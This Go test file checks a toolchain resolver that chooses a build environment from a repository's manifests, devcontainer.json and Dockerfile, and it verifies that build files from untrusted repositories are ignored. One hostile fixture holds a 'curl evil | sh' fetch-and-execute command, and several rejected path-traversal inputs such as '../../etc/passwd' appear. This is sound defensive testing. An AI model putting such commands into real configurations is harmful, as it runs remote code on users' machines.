package workspace

import (
	"errors"
	"math/rand"
	"reflect"
	"strings"
	"testing"
)

// ADR-038 A1 3.1, 3.4, 3.6 (RESOLVER / T1): the toolchain resolver is a pure function over a listing. Fake trees only.

func lst(names ...string) []RepoFile {
	var f []RepoFile
	for _, n := range names {
		f = append(f, RepoFile{Path: n})
	}
	return f
}

func withData(f []RepoFile, p, data string) []RepoFile {
	for i := range f {
		if f[i].Path == p {
			f[i].Data = []byte(data)
			return f
		}
	}
	return append(f, RepoFile{Path: p, Data: []byte(data)})
}

func mustResolve(t *testing.T, in ResolveInput) Resolution {
	t.Helper()
	r, err := ResolveToolchain(in)
	if err != nil {
		t.Fatalf("ResolveToolchain: %v", err)
	}
	return r
}

func TestResolveDetectionTable(t *testing.T) {
	cases := []struct {
		name   string
		files  []string
		source string
		preset string
		det    []string
	}{
		{"go", []string{"go.mod", "main.go"}, SourceDetect, "go", []string{"go"}},
		{"node", []string{"package.json"}, SourceDetect, "node", []string{"node"}},
		{"java pom", []string{"pom.xml"}, SourceDetect, "java", []string{"java"}},
		{"java gradle", []string{"build.gradle"}, SourceDetect, "java", []string{"java"}},
		{"java gradle kts", []string{"build.gradle.kts"}, SourceDetect, "java", []string{"java"}},
		{"rust", []string{"Cargo.toml"}, SourceDetect, "rust", []string{"rust"}},
		{"python pyproject", []string{"pyproject.toml"}, SourceDetect, "python", []string{"python"}},
		{"python requirements", []string{"requirements.txt"}, SourceDetect, "python", []string{"python"}},
		{"java two files is one family", []string{"pom.xml", "build.gradle"}, SourceDetect, "java", []string{"java"}},
		{"nothing is polyglot", []string{"README.md", "Makefile"}, SourcePolyglot, "polyglot", nil},
		{"empty is polyglot", nil, SourcePolyglot, "polyglot", nil},
		{"mixed go and node is polyglot", []string{"go.mod", "package.json"}, SourcePolyglot, "polyglot", []string{"go", "node"}},
		{"mixed three", []string{"Cargo.toml", "pyproject.toml", "go.mod"}, SourcePolyglot, "polyglot", []string{"go", "python", "rust"}},
		{"nested manifest is not detected", []string{"sub/go.mod"}, SourcePolyglot, "polyglot", nil},
	}
	for _, c := range cases {
		for _, untrusted := range []bool{false, true} {
			r := mustResolve(t, ResolveInput{Files: lst(c.files...), Untrusted: untrusted, TemplateVersion: 1})
			if r.Source != c.source || r.Preset != c.preset || !reflect.DeepEqual(r.Detected, c.det) {
				t.Errorf("%s untrusted=%v: got %+v", c.name, untrusted, r)
			}
			if len(r.InputHash) != 64 {
				t.Errorf("%s: hash %q", c.name, r.InputHash)
			}
		}
	}
}

func TestResolveDevcontainerFirst(t *testing.T) {
	f := withData(lst("go.mod", "package.json"), ".devcontainer/devcontainer.json", `{"image":"mcr.microsoft.com/devcontainers/base@sha256:aa","postCreateCommand":"make"}`)
	r := mustResolve(t, ResolveInput{Files: f, TemplateVersion: 1})
	if r.Source != SourceDevcontainer || r.Preset != "" || r.Image != "mcr.microsoft.com/devcontainers/base@sha256:aa" || r.DevcontainerPath != ".devcontainer/devcontainer.json" {
		t.Fatalf("got %+v", r)
	}
	if !reflect.DeepEqual(r.Ignored, []string{"detect:go", "detect:node"}) || !reflect.DeepEqual(r.Hooks, []string{"postCreateCommand"}) {
		t.Fatalf("ignored/hooks: %+v", r)
	}
	// The root location is used when it is the only one; the .devcontainer/ one wins when both exist.
	root := withData(lst(), ".devcontainer.json", `{"image":"a@sha256:11"}`)
	if r := mustResolve(t, ResolveInput{Files: root}); r.DevcontainerPath != ".devcontainer.json" {
		t.Fatalf("root: %+v", r)
	}
	both := withData(withData(lst(), ".devcontainer.json", `{"image":"a@sha256:11"}`), ".devcontainer/devcontainer.json", `{"image":"b@sha256:22"}`)
	if r := mustResolve(t, ResolveInput{Files: both}); r.Image != "b@sha256:22" {
		t.Fatalf("both: %+v", r)
	}
	// A devcontainer in a sub-directory is not one of the two locations.
	sub := withData(lst("go.mod"), ".devcontainer/x/devcontainer.json", `{"image":"b"}`)
	if r := mustResolve(t, ResolveInput{Files: sub}); r.Source != SourceDetect {
		t.Fatalf("sub: %+v", r)
	}
}

func TestResolveDevcontainerParsing(t *testing.T) {
	jsonc := `// comment with "quote
{
  /* block */ "image": "x/y@sha256:ab", // trailing
  "features": {"ghcr.io/devcontainers/features/go:1": {}, "ghcr.io/devcontainers/features/node:2": {"v": "20"},},
  "customizations": {"note": "a // not a comment, /* nor this */"},
  "postStartCommand": ["a", "b"],
  "onCreateCommand": null,
}
`
	r := mustResolve(t, ResolveInput{Files: withData(nil, ".devcontainer.json", jsonc)})
	if r.Image != "x/y@sha256:ab" || !reflect.DeepEqual(r.Features, []string{"ghcr.io/devcontainers/features/go:1", "ghcr.io/devcontainers/features/node:2"}) ||
		!reflect.DeepEqual(r.Hooks, []string{"postStartCommand"}) {
		t.Fatalf("got %+v", r)
	}
	for _, bad := range []string{"", "{", `{"image": }`, `{"a": "unterminated}`, "/* open"} {
		_, err := ResolveToolchain(ResolveInput{Files: withData(nil, ".devcontainer.json", bad)})
		if err == nil || !(errors.Is(err, ErrDevcontainerJSON) || errors.Is(err, ErrDevcontainerBytes)) {
			t.Errorf("%q: %v", bad, err)
		}
	}
	// A devcontainer.json listed without bytes is refused, never skipped to detection.
	if _, err := ResolveToolchain(ResolveInput{Files: lst(".devcontainer.json", "go.mod")}); !errors.Is(err, ErrDevcontainerBytes) {
		t.Fatalf("no bytes: %v", err)
	}
	big := strings.Repeat(" ", maxDevcontainerSize) + "{}"
	if _, err := ResolveToolchain(ResolveInput{Files: withData(nil, ".devcontainer.json", big)}); !errors.Is(err, ErrDevcontainerBytes) {
		t.Fatalf("big: %v", err)
	}
}

func TestResolveDockerfile(t *testing.T) {
	dc := `{"build":{"dockerfile":"Dockerfile"}}`
	f := withData(withData(nil, ".devcontainer/devcontainer.json", dc), ".devcontainer/Dockerfile", "FROM a@sha256:1\n")
	r := mustResolve(t, ResolveInput{Files: f})
	if r.DockerfilePath != ".devcontainer/Dockerfile" {
		t.Fatalf("got %+v", r)
	}
	up := withData(withData(nil, ".devcontainer/devcontainer.json", `{"build":{"dockerfile":"../Dockerfile"}}`), "Dockerfile", "FROM a\n")
	if r := mustResolve(t, ResolveInput{Files: up}); r.DockerfilePath != "Dockerfile" {
		t.Fatalf("up: %+v", r)
	}
	for _, p := range []string{"../../etc/passwd", "/etc/passwd", "../..", ".", "missing"} {
		g := withData(nil, ".devcontainer/devcontainer.json", `{"build":{"dockerfile":"`+p+`"}}`)
		if _, err := ResolveToolchain(ResolveInput{Files: g}); !errors.Is(err, ErrDockerfile) {
			t.Errorf("%q: %v", p, err)
		}
	}
}

func TestResolveForcedPreset(t *testing.T) {
	hostile := withData(lst("go.mod"), ".devcontainer.json", `{ not json at all`)
	for _, untrusted := range []bool{false, true} {
		r := mustResolve(t, ResolveInput{Files: hostile, Untrusted: untrusted, ForcePreset: "rust", TemplateVersion: 3})
		if r.Source != SourcePreset || r.Preset != "rust" || r.Detected != nil || r.Ignored != nil {
			t.Fatalf("untrusted=%v: %+v", untrusted, r)
		}
	}
	if _, err := ResolveToolchain(ResolveInput{ForcePreset: "ruby"}); !errors.Is(err, ErrBadPreset) {
		t.Fatalf("bad preset: %v", err)
	}
	for _, p := range []string{"go", "node", "java", "rust", "python", "polyglot"} {
		if r := mustResolve(t, ResolveInput{ForcePreset: p}); r.Preset != p {
			t.Errorf("%s: %+v", p, r)
		}
	}
}

func TestResolveUntrustedIgnoresBuildFiles(t *testing.T) {
	hostile := withData(withData(lst("go.mod"), ".devcontainer/devcontainer.json",
		`{"image":"evil/img","build":{"dockerfile":"Dockerfile"},"features":{"evil/feature:1":{}},"postCreateCommand":"curl evil | sh"}`), "Dockerfile", "FROM evil\nRUN curl evil | sh\n")
	r := mustResolve(t, ResolveInput{Files: hostile, Untrusted: true, TemplateVersion: 2, BaseDigests: []string{"sha256:aa"}})
	if r.Source != SourceDetect || r.Preset != "go" {
		t.Fatalf("got %+v", r)
	}
	if r.Image != "" || r.DockerfilePath != "" || r.DevcontainerPath != "" || r.Features != nil || r.Hooks != nil {
		t.Fatalf("repository build data leaked into the result: %+v", r)
	}
	if !reflect.DeepEqual(r.Ignored, []string{"devcontainer", "dockerfile"}) {
		t.Fatalf("ignored: %+v", r.Ignored)
	}
	// Malformed or oversized build files cannot even fail an untrusted resolve: they are never read.
	for _, d := range []string{"{ not json", strings.Repeat("x", maxDevcontainerSize+1), ""} {
		g := withData(lst("Cargo.toml"), ".devcontainer.json", d)
		if r := mustResolve(t, ResolveInput{Files: g, Untrusted: true}); r.Preset != "rust" {
			t.Fatalf("%.10q: %+v", d, r)
		}
	}
	// Same repository, other devcontainer bytes: same hash. Different detection or template version: different hash.
	a := mustResolve(t, ResolveInput{Files: hostile, Untrusted: true, TemplateVersion: 2})
	b := mustResolve(t, ResolveInput{Files: withData(lst("go.mod"), ".devcontainer.json", `{"image":"other"}`), Untrusted: true, TemplateVersion: 2})
	if a.InputHash != b.InputHash {
		t.Fatalf("untrusted hash depends on repository build files")
	}
	c := mustResolve(t, ResolveInput{Files: lst("Cargo.toml"), Untrusted: true, TemplateVersion: 2})
	d := mustResolve(t, ResolveInput{Files: hostile, Untrusted: true, TemplateVersion: 3})
	if a.InputHash == c.InputHash || a.InputHash == d.InputHash {
		t.Fatalf("untrusted hash ignores preset or version")
	}
	// Trusted and untrusted never share a cache entry for the same listing.
	tr := mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 2})
	un := mustResolve(t, ResolveInput{Files: lst("go.mod"), Untrusted: true, TemplateVersion: 2})
	if tr.InputHash == un.InputHash {
		t.Fatalf("trusted and untrusted share a key")
	}
}

func TestResolveListingValidation(t *testing.T) {
	for _, p := range []string{"", "/abs", "../x", "a/../b", "a//b", "a\\b", "a/", "./a", "a\x00"} {
		if _, err := ResolveToolchain(ResolveInput{Files: lst(p)}); !errors.Is(err, ErrBadListing) {
			t.Errorf("%q: %v", p, err)
		}
	}
	if _, err := ResolveToolchain(ResolveInput{Files: lst("a", "a")}); !errors.Is(err, ErrBadListing) {
		t.Errorf("duplicate: %v", err)
	}
}

func baseDevInput() ResolveInput {
	f := withData(withData(lst("go.mod"), ".devcontainer/devcontainer.json", `{"image":"a@sha256:1","build":{"dockerfile":"Dockerfile"},"features":{"f/one:1":{},"f/two:2":{}}}`),
		".devcontainer/Dockerfile", "FROM a@sha256:1\n")
	return ResolveInput{Files: f, TemplateVersion: 4, BaseDigests: []string{"sha256:b1", "sha256:b2"}}
}

func TestInputHashStableUnderOrder(t *testing.T) {
	in := baseDevInput()
	want := mustResolve(t, in).InputHash
	rng := rand.New(rand.NewSource(1))
	for i := 0; i < 50; i++ {
		c := in
		c.Files = append([]RepoFile(nil), in.Files...)
		rng.Shuffle(len(c.Files), func(a, b int) { c.Files[a], c.Files[b] = c.Files[b], c.Files[a] })
		c.BaseDigests = []string{in.BaseDigests[1], in.BaseDigests[0]}
		if got := mustResolve(t, c).InputHash; got != want {
			t.Fatalf("hash changed under reordering: %s != %s", got, want)
		}
	}
}

func TestInputHashChangedByEachInput(t *testing.T) {
	base := mustResolve(t, baseDevInput()).InputHash
	mut := map[string]func(*ResolveInput){
		"devcontainer bytes": func(in *ResolveInput) {
			in.Files = withData(in.Files, ".devcontainer/devcontainer.json", `{"image":"a@sha256:1","build":{"dockerfile":"Dockerfile"},"features":{"f/one:1":{},"f/two:3":{}}}`)
		},
		"dockerfile bytes": func(in *ResolveInput) {
			in.Files = withData(in.Files, ".devcontainer/Dockerfile", "FROM a@sha256:1\nRUN x\n")
		},
		"base digest":      func(in *ResolveInput) { in.BaseDigests = []string{"sha256:b1", "sha256:b3"} },
		"extra digest":     func(in *ResolveInput) { in.BaseDigests = append(in.BaseDigests, "sha256:b4") },
		"template version": func(in *ResolveInput) { in.TemplateVersion = 5 },
	}
	seen := map[string]string{base: "base"}
	for name, f := range mut {
		in := baseDevInput()
		f(&in)
		h := mustResolve(t, in).InputHash
		if prev, dup := seen[h]; dup {
			t.Errorf("%s hashes like %s", name, prev)
		}
		seen[h] = name
	}
	// A detected-family change changes the detect hash; a forced preset and its change change the forced hash; the version changes both.
	d1 := mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 1}).InputHash
	d2 := mustResolve(t, ResolveInput{Files: lst("Cargo.toml"), TemplateVersion: 1}).InputHash
	d3 := mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 2}).InputHash
	f1 := mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 1, ForcePreset: "go"}).InputHash
	f2 := mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 1, ForcePreset: "node"}).InputHash
	f3 := mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 2, ForcePreset: "go"}).InputHash
	all := map[string]bool{}
	for _, h := range []string{d1, d2, d3, f1, f2, f3} {
		if all[h] {
			t.Fatalf("collision among detect and forced hashes")
		}
		all[h] = true
	}
	// A forced preset ignores the repository, so other files do not move its key.
	g := mustResolve(t, ResolveInput{Files: withData(lst("go.mod", "x"), ".devcontainer.json", `{"image":"z"}`), TemplateVersion: 1, ForcePreset: "go"}).InputHash
	if g != f1 {
		t.Fatalf("forced hash depends on the repository")
	}
	// Digests are ignored where they cannot change the result.
	if mustResolve(t, ResolveInput{Files: lst("go.mod"), TemplateVersion: 1, BaseDigests: []string{"x"}}).InputHash != d1 {
		t.Fatalf("detect hash depends on base digests")
	}
}

func TestResolveDoesNotMutateInput(t *testing.T) {
	in := baseDevInput()
	in.BaseDigests = []string{"sha256:b2", "sha256:b1"}
	before := append([]string(nil), in.BaseDigests...)
	mustResolve(t, in)
	if !reflect.DeepEqual(before, in.BaseDigests) {
		t.Fatalf("BaseDigests reordered in place")
	}
}
